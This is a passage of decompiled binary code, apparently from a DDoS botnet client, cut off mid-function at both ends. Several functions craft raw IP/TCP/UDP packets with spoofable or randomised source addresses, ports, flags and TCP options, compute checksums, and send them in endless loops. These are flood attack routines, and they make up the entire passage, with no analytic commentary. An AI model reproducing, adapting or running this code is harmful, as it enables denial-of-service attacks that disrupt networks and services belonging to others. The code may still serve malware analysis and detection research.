          *(undefined2 *)(puVar25 + 6) = uVar14;
        }
        puVar25[9] = 6;
        *(int *)(puVar25 + 0xc) = iVar19;
        *(undefined4 *)(puVar25 + 0x10) =
             *(undefined4 *)(param_2 + 0x10 + (long)aiStack_3c[0] * 0x18);
        uVar14 = FUN_00408d60(sVar6);
        *(undefined2 *)(puVar25 + 0x14) = uVar14;
        uVar14 = FUN_00408d60(sVar7);
        uStack_80 = (undefined2)iVar16;
        *(undefined2 *)(puVar25 + 0x16) = uVar14;
        uVar15 = FUN_00408d60(uStack_80);
        *(uint *)(puVar25 + 0x18) = (uint)uVar15;
        *(ushort *)(puVar25 + 0x20) =
             (uVar13 & 1) << 8 | 0x50 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar25 + 0x20) & 0xc00f;
        uVar14 = FUN_004055fd();
        *(undefined2 *)(puVar25 + 0x22) = uVar14;
        if (cStack_7c != '\0') {
          puVar25[0x21] = puVar25[0x21] | 8;
        }
        FUN_00405673(puVar25 + 0x28,iVar18);
      }
      do {
        for (aiStack_3c[0] = 0; aiStack_3c[0] < (int)(uint)param_1;
            aiStack_3c[0] = aiStack_3c[0] + 1) {
          lVar27 = *(long *)(lVar24 + (long)aiStack_3c[0] * 8);
          lVar26 = (long)aiStack_3c[0] * 0x18 + param_2;
          if (*(byte *)(lVar26 + 0x14) < 0x20) {
            iVar21 = FUN_00408f30(*(undefined4 *)(lVar26 + 0x10));
            uVar22 = FUN_004055fd();
            uVar23 = FUN_00408d50((uVar22 >>
                                  (*(byte *)(param_2 + 0x14 + (long)aiStack_3c[0] * 0x18) & 0x1f)) +
                                  iVar21);
            *(undefined4 *)(lVar27 + 0x10) = uVar23;
          }
          if (iVar19 == -1) {
            uVar23 = FUN_004055fd();
            *(undefined4 *)(lVar27 + 0xc) = uVar23;
          }
          if (sVar5 == -1) {
            uVar14 = FUN_004055fd();
            *(undefined2 *)(lVar27 + 4) = uVar14;
          }
          if (sVar6 == -1) {
            uVar14 = FUN_004055fd();
            *(undefined2 *)(lVar27 + 0x14) = uVar14;
          }
          if (sVar7 == -1) {
            uVar14 = FUN_004055fd();
            *(undefined2 *)(lVar27 + 0x16) = uVar14;
          }
          if (iVar16 == 0xffff) {
            uVar23 = FUN_004055fd();
            *(undefined4 *)(lVar27 + 0x18) = uVar23;
          }
          if (iVar17 == 0xffff) {
            uVar23 = FUN_004055fd();
            *(undefined4 *)(lVar27 + 0x1c) = uVar23;
          }
          if (cVar4 != '\0') {
            FUN_00405673(lVar27 + 0x28,iVar18);
          }
          *(undefined2 *)(lVar27 + 10) = 0;
          uVar14 = FUN_00401bec(lVar27,0x14);
          *(undefined2 *)(lVar27 + 0x24) = 0;
          *(undefined2 *)(lVar27 + 10) = uVar14;
          uVar14 = FUN_00408d60((short)iVar18 + 0x14);
          uVar14 = FUN_00401c35(lVar27,lVar27 + 0x14,uVar14,iVar18 + 0x14);
          *(undefined2 *)(lVar27 + 0x24) = uVar14;
          lVar26 = (long)aiStack_3c[0] * 0x18 + param_2;
          *(undefined2 *)(lVar26 + 2) = *(undefined2 *)(lVar27 + 0x16);
          FUN_00408fb0(iVar20,lVar27,(long)iVar18 + 0x28,0x4000,lVar26,0x10);
        }
      } while( true );
    }
    FUN_00409db0(iVar20);
  }
  return;
}

// ---- FUN_004034c0 @ 004034c0 ----

void FUN_004034c0(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  char cVar1;
  short sVar2;
  short sVar3;
  ushort uVar4;
  undefined2 uVar5;
  undefined2 uVar6;
  int iVar7;
  int iVar8;
  uint uVar9;
  undefined4 uVar10;
  long lVar11;
  undefined *puVar12;
  ushort uVar13;
  long lVar14;
  undefined8 local_48;
  undefined8 uStack_40;
  
  lVar11 = FUN_00406d80(param_1,4);
  sVar2 = FUN_004019cd(param_3,param_4,7,0xffff);
  sVar3 = FUN_004019cd(param_3,param_4,6,0xffff);
  uVar4 = FUN_004019cd(param_3,param_4,0,0x400);
  cVar1 = FUN_004019cd(param_3,param_4,1,1);
  local_48 = 0;
  uStack_40 = 0;
  if (sVar3 == -1) {
    uVar5 = FUN_004055fd();
  }
  else {
    uVar5 = FUN_00408d60(sVar3);
  }
  lVar14 = 0;
  while( true ) {
    if ((int)(uint)param_1 <= (int)lVar14) {
      puVar12 = &DAT_0040c000;
      uVar13 = 0x32;
      if (cVar1 != '\0') {
        puVar12 = (undefined *)thunk_FUN_004083d0(uVar4 + 1);
        FUN_00405673(puVar12,uVar4);
        uVar13 = uVar4;
      }
      do {
        for (lVar14 = 0; (int)lVar14 < (int)(uint)param_1; lVar14 = lVar14 + 1) {
          FUN_00408fa0(*(undefined4 *)(lVar11 + lVar14 * 4),puVar12,uVar13,0x4000);
        }
      } while( true );
    }
    if (sVar2 == -1) {
      uVar6 = FUN_004055fd();
    }
    else {
      uVar6 = FUN_00408d60(sVar2);
    }
    *(undefined2 *)(param_2 + 2) = uVar6;
    iVar7 = FUN_00409020(2,2,0);
    *(int *)(lVar11 + lVar14 * 4) = iVar7;
    if (iVar7 == -1) break;
    local_48 = (ulong)CONCAT22(uVar5,2);
    FUN_00408c80(iVar7,&local_48,0x10);
    if (*(byte *)(param_2 + 0x14) < 0x20) {
      iVar8 = FUN_00408f30(*(undefined4 *)(param_2 + 0x10));
      uVar9 = FUN_004055fd();
      uVar10 = FUN_00408d50(iVar8 + (uVar9 >> (*(byte *)(param_2 + 0x14) & 0x1f)));
      *(undefined4 *)(param_2 + 4) = uVar10;
    }
    lVar14 = lVar14 + 1;
    FUN_00408cb0(iVar7,param_2,0x10);
    param_2 = param_2 + 0x18;
  }
  return;
}

// ---- FUN_0040369f @ 0040369f ----

void FUN_0040369f(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  char cVar1;
  short sVar2;
  short sVar3;
  undefined2 uVar4;
  undefined2 uVar5;
  undefined2 uVar6;
  int iVar7;
  int iVar8;
  uint uVar9;
  undefined4 uVar10;
  long lVar11;
  long lVar12;
  undefined8 uVar13;
  long lVar14;
  undefined8 local_48;
  undefined8 uStack_40;
  
  lVar11 = FUN_00406d80(param_1,8);
  lVar12 = FUN_00406d80(param_1,4);
  sVar2 = FUN_004019cd(param_3,param_4,7,0xffff);
  sVar3 = FUN_004019cd(param_3,param_4,6,0xffff);
  uVar4 = FUN_004019cd(param_3,param_4,0,0x5b2);
  cVar1 = FUN_004019cd(param_3,param_4,1,1);
  local_48 = 0;
  uStack_40 = 0;
  if (sVar3 == -1) {
    uVar5 = FUN_004055fd();
  }
  else {
    uVar5 = FUN_00408d60(sVar3);
  }
  lVar14 = 0;
  while( true ) {
    if ((int)(uint)param_1 <= (int)lVar14) {
      do {
        for (lVar14 = 0; (int)lVar14 < (int)(uint)param_1; lVar14 = lVar14 + 1) {
          uVar13 = *(undefined8 *)(lVar11 + lVar14 * 8);
          if (cVar1 != '\0') {
            FUN_00405673(uVar13,uVar4);
          }
          FUN_00408fa0(*(undefined4 *)(lVar12 + lVar14 * 4),uVar13,uVar4,0x4000);
        }
      } while( true );
    }
    FUN_004090e0();
    uVar13 = FUN_00406d80(0xffff,1);
    *(undefined8 *)(lVar11 + lVar14 * 8) = uVar13;
    if (sVar2 == -1) {
      uVar6 = FUN_004055fd();
    }
    else {
      uVar6 = FUN_00408d60(sVar2);
    }
    *(undefined2 *)(param_2 + 2) = uVar6;
    iVar7 = FUN_00409020(2,2,0);
    *(int *)(lVar12 + lVar14 * 4) = iVar7;
    if (iVar7 == -1) break;
    local_48 = (ulong)CONCAT22(uVar5,2);
    FUN_00408c80(iVar7,&local_48,0x10);
    if (*(byte *)(param_2 + 0x14) < 0x20) {
      iVar8 = FUN_00408f30(*(undefined4 *)(param_2 + 0x10));
      uVar9 = FUN_004055fd();
      uVar10 = FUN_00408d50(iVar8 + (uVar9 >> (*(byte *)(param_2 + 0x14) & 0x1f)));
      *(undefined4 *)(param_2 + 4) = uVar10;
    }
    lVar14 = lVar14 + 1;
    FUN_00408cb0(iVar7,param_2,0x10);
    param_2 = param_2 + 0x18;
  }
  return;
}

// ---- FUN_00403891 @ 00403891 ----

void FUN_00403891(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  short sVar4;
  short sVar5;
  short sVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  ushort uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  uint uVar20;
  undefined4 uVar21;
  long lVar22;
  long lVar23;
  undefined1 *puVar24;
  long lVar25;
  undefined2 local_80;
  char local_7c;
  int local_3c [3];
  
  lVar22 = FUN_00406d80(param_1,8);
  uVar1 = FUN_004019cd(param_3,param_4,2,0);
  sVar4 = FUN_004019cd(param_3,param_4,3,0xffff);
  uVar2 = FUN_004019cd(param_3,param_4,4,0x40);
  cVar3 = FUN_004019cd(param_3,param_4,5,1);
  sVar5 = FUN_004019cd(param_3,param_4,6,0xffff);
  sVar6 = FUN_004019cd(param_3,param_4,7,0xffff);
  iVar15 = FUN_004019cd(param_3,param_4,0x11,0xffff);
  iVar16 = FUN_004019cd(param_3,param_4,0x12,0);
  uVar7 = FUN_004019cd(param_3,param_4,0xb,0);
  uVar8 = FUN_004019cd(param_3,param_4,0xc,0);
  uVar9 = FUN_004019cd(param_3,param_4,0xd,0);
  uVar10 = FUN_004019cd(param_3,param_4,0xe,0);
  uVar11 = FUN_004019cd(param_3,param_4,0xf,0);
  uVar12 = FUN_004019cd(param_3,param_4,0x10,0);
  iVar17 = FUN_004019fb(param_3,param_4,0x19,DAT_0040e740);
  iVar18 = FUN_00409020(2,3,6);
  if (iVar18 != -1) {
    local_3c[0] = 1;
    iVar19 = FUN_00408ff0(iVar18,0,3,local_3c,4);
    if (iVar19 != -1) {
      local_3c[0] = 0;
      while( true ) {
        if ((int)(uint)param_1 <= local_3c[0]) break;
        FUN_004090e0();
        lVar23 = (long)local_3c[0];
        puVar24 = (undefined1 *)FUN_00406d80(0xffff,1);
        *puVar24 = 0x45;
        *(undefined1 **)(lVar22 + lVar23 * 8) = puVar24;
        puVar24[1] = uVar1;
        uVar13 = FUN_00408d60(0x3c);
        *(undefined2 *)(puVar24 + 2) = uVar13;
        uVar13 = FUN_00408d60(sVar4);
        puVar24[8] = uVar2;
        *(undefined2 *)(puVar24 + 4) = uVar13;
        if (cVar3 != '\0') {
          uVar13 = FUN_00408d60(0x4000);
          *(undefined2 *)(puVar24 + 6) = uVar13;
        }
        puVar24[9] = 6;
        *(int *)(puVar24 + 0xc) = iVar17;
        *(undefined4 *)(puVar24 + 0x10) = *(undefined4 *)(param_2 + 0x10 + (long)local_3c[0] * 0x18)
        ;
        uVar13 = FUN_00408d60(sVar5);
        *(undefined2 *)(puVar24 + 0x14) = uVar13;
        uVar13 = FUN_00408d60(sVar6);
        local_80 = (undefined2)iVar15;
        *(undefined2 *)(puVar24 + 0x16) = uVar13;
        uVar14 = FUN_00408d60(local_80);
        *(undefined2 *)(puVar24 + 0x28) = 0x402;
        *(uint *)(puVar24 + 0x18) = (uint)uVar14;
        *(ushort *)(puVar24 + 0x20) =
             (uVar12 & 1) << 8 | 0xa0 | (uVar11 & 1) << 9 | (uVar10 & 1) << 10 | (uVar9 & 1) << 0xb
             | (uVar8 & 1) << 0xc | (uVar7 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar24 + 0x20) & 0xc00f;
        uVar20 = FUN_004055fd();
        uVar13 = FUN_00408d60((uVar20 & 0xf) + 0x578);
        *(undefined4 *)(puVar24 + 0x2c) = 0xa080204;
        *(undefined2 *)(puVar24 + 0x2a) = uVar13;
        uVar21 = FUN_004055fd();
        *(undefined4 *)(puVar24 + 0x30) = uVar21;
        *(undefined8 *)(puVar24 + 0x34) = 0x603030100000000;
        local_3c[0] = local_3c[0] + 1;
      }
      local_7c = (char)uVar7;
      do {
        for (local_3c[0] = 0; local_3c[0] < (int)(uint)param_1; local_3c[0] = local_3c[0] + 1) {
          lVar23 = *(long *)(lVar22 + (long)local_3c[0] * 8);
          lVar25 = (long)local_3c[0] * 0x18 + param_2;
          if (*(byte *)(lVar25 + 0x14) < 0x20) {
            iVar19 = FUN_00408f30(*(undefined4 *)(lVar25 + 0x10));
            uVar20 = FUN_004055fd();
            uVar21 = FUN_00408d50((uVar20 >>
                                  (*(byte *)(param_2 + 0x14 + (long)local_3c[0] * 0x18) & 0x1f)) +
                                  iVar19);
            *(undefined4 *)(lVar23 + 0x10) = uVar21;
          }
          if (iVar17 == -1) {
            uVar21 = FUN_004055fd();
            *(undefined4 *)(lVar23 + 0xc) = uVar21;
          }
          if (sVar4 == -1) {
            uVar13 = FUN_004055fd();
            *(undefined2 *)(lVar23 + 4) = uVar13;
          }
          if (sVar5 == -1) {
            uVar13 = FUN_004055fd();
            *(undefined2 *)(lVar23 + 0x14) = uVar13;
          }
          if (sVar6 == -1) {
            uVar13 = FUN_004055fd();
            *(undefined2 *)(lVar23 + 0x16) = uVar13;
          }
          if (iVar15 == 0xffff) {
            uVar21 = FUN_004055fd();
            *(undefined4 *)(lVar23 + 0x18) = uVar21;
          }
          if (iVar16 == 0xffff) {
            uVar21 = FUN_004055fd();
            *(undefined4 *)(lVar23 + 0x1c) = uVar21;
          }
          if (local_7c != '\0') {
            uVar13 = FUN_004055fd();
            *(undefined2 *)(lVar23 + 0x26) = uVar13;
          }
          *(undefined2 *)(lVar23 + 10) = 0;
          uVar13 = FUN_00401bec(lVar23,0x14);
          *(undefined2 *)(lVar23 + 0x24) = 0;
          *(undefined2 *)(lVar23 + 10) = uVar13;
          uVar13 = FUN_00408d60(0x28);
          uVar13 = FUN_00401c35(lVar23,lVar23 + 0x14,uVar13,0x28);
          *(undefined2 *)(lVar23 + 0x24) = uVar13;
          lVar25 = (long)local_3c[0] * 0x18 + param_2;
          *(undefined2 *)(lVar25 + 2) = *(undefined2 *)(lVar23 + 0x16);
          FUN_00408fb0(iVar18,lVar23,0x3c,0x4000,lVar25,0x10);
        }
      } while( true );
    }
    FUN_00409db0(iVar18);
  }
  return;
}

// ---- FUN_00403d34 @ 00403d34 ----

void FUN_00403d34(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  long lVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  short sVar5;
  short sVar6;
  short sVar7;
  undefined2 uVar8;
  int iVar9;
  int iVar10;
  uint uVar11;
  undefined4 uVar12;
  long lVar13;
  undefined8 uVar14;
  undefined1 *puVar15;
  long lVar16;
  int local_40;
  int local_3c [3];
  
  lVar13 = FUN_00406d80(param_1,8);
  uVar2 = FUN_004019cd(param_3,param_4,2,0);
  sVar5 = FUN_004019cd(param_3,param_4,3,0xffff);
  uVar3 = FUN_004019cd(param_3,param_4,4,0x40);
  cVar4 = FUN_004019cd(param_3,param_4,5,0);
  sVar6 = FUN_004019cd(param_3,param_4,6,0xffff);
  sVar7 = FUN_004019cd(param_3,param_4,7,0x6987);
  FUN_00405d03(2);
  uVar14 = FUN_00405d15(2,local_3c);
  iVar9 = FUN_00409020(2,3,0x11);
  if (iVar9 != -1) {
    local_40 = 1;
    iVar10 = FUN_00408ff0(iVar9,0,3,&local_40,4);
    if (iVar10 != -1) {
      iVar10 = 0;
      while (iVar10 < (int)(uint)param_1) {
        local_40 = iVar10;
        puVar15 = (undefined1 *)FUN_00406d80(0x80,1);
        *puVar15 = 0x45;
        *(undefined1 **)(lVar13 + (long)iVar10 * 8) = puVar15;
        puVar15[1] = uVar2;
        uVar8 = FUN_00408d60((short)local_3c[0] + 0x20);
        *(undefined2 *)(puVar15 + 2) = uVar8;
        uVar8 = FUN_00408d60(sVar5);
        puVar15[8] = uVar3;
        *(undefined2 *)(puVar15 + 4) = uVar8;
        if (cVar4 != '\0') {
          uVar8 = FUN_00408d60(0x4000);
          *(undefined2 *)(puVar15 + 6) = uVar8;
        }
        uVar12 = DAT_0040e740;
        puVar15[9] = 0x11;
        *(undefined4 *)(puVar15 + 0xc) = uVar12;
        *(undefined4 *)(puVar15 + 0x10) = *(undefined4 *)(param_2 + 0x10 + (long)local_40 * 0x18);
        uVar8 = FUN_00408d60(sVar6);
        *(undefined2 *)(puVar15 + 0x14) = uVar8;
        uVar8 = FUN_00408d60(sVar7);
        *(undefined2 *)(puVar15 + 0x16) = uVar8;
        uVar8 = FUN_00408d60((short)local_3c[0] + 0xc);
        *(undefined4 *)(puVar15 + 0x1c) = 0xffffffff;
        *(undefined2 *)(puVar15 + 0x18) = uVar8;
        FUN_004061fa(puVar15 + 0x20,uVar14,local_3c[0]);
        iVar10 = local_40 + 1;
      }
      do {
        for (local_40 = 0; local_40 < (int)(uint)param_1; local_40 = local_40 + 1) {
          lVar1 = *(long *)(lVar13 + (long)local_40 * 8);
          lVar16 = (long)local_40 * 0x18 + param_2;
          if (*(byte *)(lVar16 + 0x14) < 0x20) {
            iVar10 = FUN_00408f30(*(undefined4 *)(lVar16 + 0x10));
            uVar11 = FUN_004055fd();
            uVar12 = FUN_00408d50((uVar11 >>
                                  (*(byte *)(param_2 + 0x14 + (long)local_40 * 0x18) & 0x1f)) +
                                  iVar10);
            *(undefined4 *)(lVar1 + 0x10) = uVar12;
          }
          if (sVar5 == -1) {
            uVar8 = FUN_004055fd();
            *(undefined2 *)(lVar1 + 4) = uVar8;
          }
          if (sVar6 == -1) {
            uVar8 = FUN_004055fd();
            *(undefined2 *)(lVar1 + 0x14) = uVar8;
          }
          if (sVar7 == -1) {
            uVar8 = FUN_004055fd();
            *(undefined2 *)(lVar1 + 0x16) = uVar8;
          }
          *(undefined2 *)(lVar1 + 10) = 0;
          uVar8 = FUN_00401bec(lVar1,0x14);
          *(undefined2 *)(lVar1 + 0x1a) = 0;
          *(undefined2 *)(lVar1 + 10) = uVar8;
          uVar8 = FUN_00401c35(lVar1,lVar1 + 0x14,*(undefined2 *)(lVar1 + 0x18),local_3c[0] + 0xc);
          *(undefined2 *)(lVar1 + 0x1a) = uVar8;
          lVar16 = (long)local_40 * 0x18 + param_2;
          *(undefined2 *)(lVar16 + 2) = *(undefined2 *)(lVar1 + 0x16);
          FUN_00408fb0(iVar9,lVar1,(long)local_3c[0] + 0x20,0x4000,lVar16,0x10);
        }
      } while( true );
    }
    FUN_00409db0(iVar9);
  }
  return;
}

// ---- FUN_004040a7 @ 004040a7 ----

void FUN_004040a7(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  char cVar1;
  short sVar2;
  short sVar3;
  undefined2 uVar4;
  undefined2 uVar5;
  undefined2 uVar6;
  int iVar7;
  int iVar8;
  uint uVar9;
  undefined4 uVar10;
  long lVar11;
  long lVar12;
  undefined8 uVar13;
  long lVar14;
  undefined8 local_48;
  undefined8 uStack_40;
  
  lVar11 = FUN_00406d80(param_1,8);
  lVar12 = FUN_00406d80(param_1,4);
  sVar2 = FUN_004019cd(param_3,param_4,7,0xffff);
  sVar3 = FUN_004019cd(param_3,param_4,6,0xffff);
  uVar4 = FUN_004019cd(param_3,param_4,0,0x1000);
  cVar1 = FUN_004019cd(param_3,param_4,1,1);
  local_48 = 0;
  uStack_40 = 0;
  if (sVar3 == -1) {
    uVar5 = FUN_004055fd();
  }
  else {
    uVar5 = FUN_00408d60(sVar3);
  }
  lVar14 = 0;
  while( true ) {
    if ((int)(uint)param_1 <= (int)lVar14) {
      do {
        for (lVar14 = 0; (int)lVar14 < (int)(uint)param_1; lVar14 = lVar14 + 1) {
          uVar13 = *(undefined8 *)(lVar11 + lVar14 * 8);
          if (cVar1 != '\0') {
            FUN_00405673(uVar13,uVar4);
          }
          FUN_00408fa0(*(undefined4 *)(lVar12 + lVar14 * 4),uVar13,uVar4,0x4000);
        }
      } while( true );
    }
    uVar13 = FUN_00406d80(0xffff,1);
    *(undefined8 *)(lVar11 + lVar14 * 8) = uVar13;
    if (sVar2 == -1) {
      uVar6 = FUN_004055fd();
    }
    else {
      uVar6 = FUN_00408d60(sVar2);
    }
    *(undefined2 *)(param_2 + 2) = uVar6;
    iVar7 = FUN_00409020(2,2,0x11);
    *(int *)(lVar12 + lVar14 * 4) = iVar7;
    if (iVar7 == -1) break;
    local_48 = (ulong)CONCAT22(uVar5,2);
    FUN_00408c80(iVar7,&local_48,0x10);
    if (*(byte *)(param_2 + 0x14) < 0x20) {
      iVar8 = FUN_00408f30(*(undefined4 *)(param_2 + 0x10));
      uVar9 = FUN_004055fd();
      uVar10 = FUN_00408d50(iVar8 + (uVar9 >> (*(byte *)(param_2 + 0x14) & 0x1f)));
      *(undefined4 *)(param_2 + 4) = uVar10;
    }
    lVar14 = lVar14 + 1;
    FUN_00408cb0(iVar7,param_2,0x10);
    param_2 = param_2 + 0x18;
  }
  return;
}

// ---- FUN_00404297 @ 00404297 ----

void FUN_00404297(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  undefined1 uVar1;
  char cVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  short sVar9;
  short sVar10;
  short sVar11;
  undefined2 uVar12;
  ushort uVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  uint uVar20;
  undefined4 uVar21;
  uint uVar22;
  uint uVar23;
  long lVar24;
  undefined1 *puVar25;
  ulong uVar26;
  long lVar27;
  long lVar28;
  undefined4 *puVar29;
  undefined4 *puVar30;
  byte bVar31;
  undefined2 local_d8;
  int local_a8;
  undefined8 local_a1;
  undefined4 uStack_99;
  char cStack_95;
  char cStack_94;
  char cStack_93;
  char cStack_92;
  undefined1 uStack_91;
  undefined7 local_90;
  undefined1 uStack_89;
  undefined4 local_88 [9];
  undefined4 local_64 [13];
  
  bVar31 = 0;
  FUN_004055ba();
  lVar24 = FUN_00406d80(param_1,8);
  uVar1 = FUN_004019cd(param_3,param_4,2,0);
  sVar9 = FUN_004019cd(param_3,param_4,3,0xffff);
  iVar14 = FUN_004019cd(param_3,param_4,4,0x40);
  cVar2 = FUN_004019cd(param_3,param_4,5,0);
  sVar10 = FUN_004019cd(param_3,param_4,6,0xffff);
  sVar11 = FUN_004019cd(param_3,param_4,7,0xffff);
  iVar15 = FUN_004019cd(param_3,param_4,0x11,0xffff);
  iVar16 = FUN_004019cd(param_3,param_4,0x12,0);
  bVar3 = FUN_004019cd(param_3,param_4,0xb,0);
  bVar4 = FUN_004019cd(param_3,param_4,0xc,0);
  bVar5 = FUN_004019cd(param_3,param_4,0xd,0);
  bVar6 = FUN_004019cd(param_3,param_4,0xe,0);
  bVar7 = FUN_004019cd(param_3,param_4,0xf,1);
  bVar8 = FUN_004019cd(param_3,param_4,0x10,0);
  FUN_004019cd(param_3,param_4,1,0);
  iVar17 = FUN_004019fb(param_3,param_4,0x19,DAT_0040e740);
  iVar18 = FUN_00409020(2,3,6);
  if (iVar18 != -1) {
    local_a8 = 1;
    iVar19 = FUN_00408ff0(iVar18,0,3,&local_a8,4);
    if (iVar19 != -1) {
      for (local_a8 = 0; local_a8 < (int)(uint)param_1; local_a8 = local_a8 + 1) {
        lVar28 = (long)local_a8;
        puVar25 = (undefined1 *)FUN_00406d80(0x5e6,1);
        *puVar25 = 0x45;
        *(undefined1 **)(lVar24 + lVar28 * 8) = puVar25;
        puVar25[1] = uVar1;
        uVar12 = FUN_00408d60(0x40);
        *(undefined2 *)(puVar25 + 2) = uVar12;
        uVar12 = FUN_00408d60(sVar9);
        *(undefined2 *)(puVar25 + 4) = uVar12;
        uVar12 = FUN_00408d60(0x4000);
        *(undefined2 *)(puVar25 + 6) = uVar12;
        if ((char)iVar14 == '\0') {
          uVar26 = FUN_004055fd();
          iVar14 = (int)((uVar26 & 0xffffffff) % 0x1f) + 100;
        }
        puVar25[8] = (char)iVar14;
        if (cVar2 != '\0') {
          uVar12 = FUN_00408d60(0x4000);
          *(undefined2 *)(puVar25 + 6) = uVar12;
        }
        puVar25[9] = 6;
        *(int *)(puVar25 + 0xc) = iVar17;
        *(undefined4 *)(puVar25 + 0x10) = *(undefined4 *)(param_2 + 0x10 + (long)local_a8 * 0x18);
        uVar12 = FUN_00408d60(sVar10);
        *(undefined2 *)(puVar25 + 0x14) = uVar12;
        uVar12 = FUN_00408d60(sVar11);
        local_d8 = (undefined2)iVar15;
        *(undefined2 *)(puVar25 + 0x16) = uVar12;
        uVar13 = FUN_00408d60(local_d8);
        puVar29 = &DAT_0040c080;
        puVar30 = local_64;
        for (lVar28 = 0xb; lVar28 != 0; lVar28 = lVar28 + -1) {
          *puVar30 = *puVar29;
          puVar29 = puVar29 + (ulong)bVar31 * -2 + 1;
          puVar30 = puVar30 + (ulong)bVar31 * -2 + 1;
        }
        *(uint *)(puVar25 + 0x18) = (uint)uVar13;
        puVar29 = &DAT_0040c0c0;
        puVar30 = local_88;
        for (lVar28 = 9; lVar28 != 0; lVar28 = lVar28 + -1) {
          *puVar30 = *puVar29;
          puVar29 = puVar29 + (ulong)bVar31 * -2 + 1;
          puVar30 = puVar30 + (ulong)bVar31 * -2 + 1;
        }
        puVar25[0x21] =
             (bVar7 & 1) * '\x02' | bVar8 & 1 | (bVar6 & 1) << 2 | (bVar5 & 1) << 3 |
             (bVar4 & 1) << 4 | (bVar3 & 1) << 5 | puVar25[0x21] & 0xc0;
        local_a1 = 0x703030114050402;
        local_90 = 0x204000000;
        uStack_89 = 0;
        uStack_99 = 0xa080101;
        cStack_95 = 0x32;
        cStack_94 = 0xb7;
        cStack_93 = 0x31;
        cStack_92 = 0x58;
        uStack_91 = 0;
        uVar26 = FUN_004055fd();
        local_a1._0_4_ = CONCAT13((char)local_88[(uVar26 & 0xffffffff) % 9],(undefined3)local_a1);
        uVar26 = FUN_004055fd();
        local_a1 = CONCAT17((char)((uVar26 & 0xffffffff) % 6) + '\x06',(undefined7)local_a1);
        uVar26 = FUN_004055fd();
        cStack_95 = (char)((uVar26 & 0xffffffff) % 0xfa) + '\x01';
        uVar26 = FUN_004055fd();
        cStack_94 = (char)((uVar26 & 0xffffffff) % 0xfa) + '\x01';
        uVar26 = FUN_004055fd();
        cStack_93 = (char)((uVar26 & 0xffffffff) % 0xfa) + '\x01';
        uVar26 = FUN_004055fd();
        cStack_92 = (char)((uVar26 & 0xffffffff) % 0xfa) + '\x01';
        uVar26 = FUN_004055fd();
        uVar12 = FUN_00408d60(*(undefined2 *)(local_64 + (uVar26 & 0xffffffff) % 0xb));
        *(undefined2 *)(puVar25 + 0x22) = uVar12;
        *(undefined4 *)(puVar25 + 0x28) = (undefined4)local_a1;
        *(undefined4 *)(puVar25 + 0x2c) = local_a1._4_4_;
        *(undefined4 *)(puVar25 + 0x30) = uStack_99;
        *(uint *)(puVar25 + 0x34) =
             CONCAT13(cStack_92,CONCAT12(cStack_93,CONCAT11(cStack_94,cStack_95)));
        *(ulong *)(puVar25 + 0x38) = CONCAT71(local_90,uStack_91);
        puVar25[0x20] = puVar25[0x20] & 0xf | 0xb0;
      }
      do {
        for (local_a8 = 0; local_a8 < (int)(uint)param_1; local_a8 = local_a8 + 1) {
          lVar28 = *(long *)(lVar24 + (long)local_a8 * 8);
          lVar27 = (long)local_a8 * 0x18 + param_2;
          if (*(byte *)(lVar27 + 0x14) < 0x20) {
            iVar14 = FUN_00408f30(*(undefined4 *)(lVar27 + 0x10));
            uVar20 = FUN_004055fd();
            uVar21 = FUN_00408d50((uVar20 >>
                                  (*(byte *)(param_2 + 0x14 + (long)local_a8 * 0x18) & 0x1f)) +
                                  iVar14);
            *(undefined4 *)(lVar28 + 0x10) = uVar21;
          }
          if (iVar17 == -1) {
            uVar20 = FUN_004055fd();
            uVar22 = FUN_004055fd();
            uVar23 = FUN_004055fd();
            bVar3 = FUN_004055fd();
            *(uint *)(lVar28 + 0xc) =
                 (uint)bVar3 | uVar20 & 0xff000000 | uVar22 & 0xff0000 | uVar23 & 0xff00;
          }
          if (sVar9 == -1) {
            uVar12 = FUN_004055fd();
            *(undefined2 *)(lVar28 + 4) = uVar12;
          }
          if (sVar10 == -1) {
            uVar12 = FUN_004055fd();
            *(undefined2 *)(lVar28 + 0x14) = uVar12;
          }
          if (sVar11 == -1) {
            uVar12 = FUN_004055fd();
            *(undefined2 *)(lVar28 + 0x16) = uVar12;
          }
          if (iVar15 == 0xffff) {
            uVar21 = FUN_004055fd();
            *(undefined4 *)(lVar28 + 0x18) = uVar21;
          }
          if (iVar16 == 0xffff) {
            uVar21 = FUN_004055fd();
            *(undefined4 *)(lVar28 + 0x1c) = uVar21;
          }
          *(undefined2 *)(lVar28 + 10) = 0;
          uVar12 = FUN_00401bec(lVar28,0x14);
          *(undefined2 *)(lVar28 + 0x24) = 0;
          *(undefined2 *)(lVar28 + 10) = uVar12;
          uVar12 = FUN_00408d60(0x2c);
          uVar12 = FUN_00401c35(lVar28,lVar28 + 0x14,uVar12,0x2c);
          *(undefined2 *)(lVar28 + 0x24) = uVar12;
          lVar27 = (long)local_a8 * 0x18 + param_2;
          *(undefined2 *)(lVar27 + 2) = *(undefined2 *)(lVar28 + 0x16);
          FUN_00408fb0(iVar18,lVar28,0x40,0x4000,lVar27,0x10);
        }
      } while( true );
    }
    FUN_00409db0(iVar18);
  }
  return;
}

// ---- FUN_00404864 @ 00404864 ----

void FUN_00404864(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  short sVar5;
  short sVar6;
  short sVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
